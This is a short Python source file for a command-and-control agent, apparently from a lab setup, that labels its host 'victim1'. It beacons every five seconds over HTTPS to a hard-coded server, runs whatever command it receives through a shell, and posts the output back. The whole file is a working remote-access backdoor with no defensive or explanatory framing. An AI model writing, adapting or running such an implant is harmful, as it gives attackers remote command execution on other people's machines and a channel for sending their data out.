import ssl, time, subprocess, http.client, json

SERVER_HOST = "10.10.50.10"
SERVER_PORT = 8443
CERT_FILE   = "certificates/server.crt"
AGENT_ID    = "victim1"
INTERVAL    = 5

def make_conn():
    ctx = ssl.create_default_context(cafile=CERT_FILE)
    ctx.check_hostname = False
    return http.client.HTTPSConnection(SERVER_HOST, SERVER_PORT, context=ctx, timeout=10)

def post(path, body):
    conn = make_conn()
    conn.request("POST", path, body=body, headers={"Content-Length": str(len(body))})
    resp = conn.getresponse()
    data = resp.read()
    conn.close()
    return data

def beacon():
    payload = json.dumps({"agent": AGENT_ID}).encode("utf-8")
    resp = post("/beacon", payload)
    data = json.loads(resp.decode("utf-8"))
    return data.get("cmd", "noop")

def send_result(output):
    payload = json.dumps({"agent": AGENT_ID, "output": output}).encode("utf-8")
    post("/result", payload)

print(f"[*] PLAIN Agent {AGENT_ID} started. Beaconing every {INTERVAL}s")
while True:
    try:
        cmd = beacon()
        print(f"[>] Got: {cmd}")
        if cmd == "noop":
            pass
        elif cmd == "exit":
            break
        else:
            out = subprocess.run(cmd, shell=True,
                                 capture_output=True,
                                 text=True, timeout=30)
            result = out.stdout + out.stderr
            if not result:
                result = "[no output]"
            print(f"[<] Result: {result[:80]}")
            send_result(result)
    except Exception as e:
        print(f"[!] Error: {e}")
    time.sleep(INTERVAL)
